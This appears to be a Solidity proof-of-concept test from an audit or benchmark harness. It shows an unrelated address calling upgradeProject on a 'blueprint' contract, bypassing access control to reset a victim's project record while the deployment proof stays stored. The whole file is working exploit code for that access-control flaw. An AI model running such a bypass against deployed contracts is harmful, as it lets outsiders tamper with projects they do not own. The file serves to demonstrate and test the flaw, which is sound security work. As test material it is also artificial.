// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        // Victim creates a project with a private deployment request
        vm.prank(victim);
        bytes32 reqID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId, "proposal-data", worker, "https://example.com"
        );

        // Worker submits proof of deployment
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, reqID, "proof-data");
        assertEq(blueprint.getDeploymentProof(reqID), "proof-data", "proof not stored");

        // Unrelated EOA resets the project record via upgradeProject
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")), projectId
        );
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "access-control bypass failed");

        // Proof remains stored even though project record was reset
        assertEq(blueprint.getDeploymentProof(reqID), "proof-data", "proof should remain");
    }
}
